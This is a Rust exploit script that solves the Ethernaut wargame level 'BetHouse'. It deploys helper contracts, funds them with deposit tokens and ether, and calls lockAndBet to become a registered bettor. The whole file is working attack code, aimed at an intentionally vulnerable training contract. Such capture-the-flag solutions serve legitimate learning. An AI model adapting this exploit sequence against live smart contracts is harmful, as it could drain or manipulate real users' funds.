//! Ethernaut 34 — BetHouse.
//!
//! Goal: be registered as a bettor: someone holding 20 wrapped tokens with
//! locked deposits must place the bet.
//!
//! https://github.com/ethernaut/blob/d05643a/contracts/src/levels/BetHouse.sol

use alloy::primitives::U256;
use async_trait::async_trait;
use ctf::ethereum::ethernaut::lvl34_bet_house::*;
use ctf::{Actor, to_ether};

alloy::sol!(
    #[sol(rpc)]
    Bettor,
    "out/BetHouseHelper.sol/Bettor.json"
);
alloy::sol!(
    #[sol(rpc)]
    Friend,
    "out/BetHouseHelper.sol/Friend.json"
);

pub struct Exploit;

#[async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Self::Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let provider = offender.provider();
        let house = BetHouse::new(target.bet_house, provider.clone());
        let pool = Pool::new(house.pool().call().await?, provider.clone());
        let deposit_token =
            PoolToken::new(pool.depositToken().call().await?, provider.clone());
        let wrapped = pool.wrappedToken().call().await?;

        let friend = Friend::deploy(provider.clone()).await?;
        let bettor = Bettor::deploy(
            provider.clone(),
            *pool.address(),
            *deposit_token.address(),
            wrapped,
            *friend.address(),
        )
        .await?;
        let bettor_address = *bettor.address();

        // The level gives five deposit tokens; they are enough for both
        // deposits.
        let five = U256::from(5u8);
        deposit_token
            .transfer(bettor_address, five)
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        bettor
            .start(five)
            .value(U256::from(10u8).pow(U256::from(15)))
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;

        friend
            .lockAndBet(*pool.address(), target.bet_house, offender.address())
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        Ok(())
    }
}
